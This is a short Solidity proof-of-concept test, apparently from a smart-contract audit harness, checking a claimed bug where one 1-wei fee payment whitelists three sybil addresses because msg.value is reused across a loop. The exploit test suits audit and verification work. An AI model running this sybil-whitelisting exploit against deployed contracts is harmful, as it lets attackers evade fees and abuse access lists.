// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9106_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address[] memory sybils = new address[](3);
        sybils[0] = address(0x1001);
        sybils[1] = address(0x1002);
        sybils[2] = address(0x1003);

        // Before: none of the sybils are whitelisted
        for (uint256 i = 0; i < sybils.length; i++) {
            assertFalse(blueprint.isWhitelistUser(sybils[i]), "already whitelisted");
        }

        // Owner bulk-whitelists N sybils with a single fee payment.
        // Claimed bug: msg.value is reused across the loop, so one payment whitelists all N.
        vm.prank(address(this));
        (bool ok,) = address(blueprint).call{value: 1 wei}(
            abi.encodeWithSignature("setWhitelistAddresses(address[])", sybils)
        );
        assertTrue(ok, "setWhitelistAddresses with value failed");

        // After: all sybils should be whitelisted if the single-fee loop bug exists
        for (uint256 i = 0; i < sybils.length; i++) {
            assertTrue(blueprint.isWhitelistUser(sybils[i]), "not whitelisted");
        }
    }
}
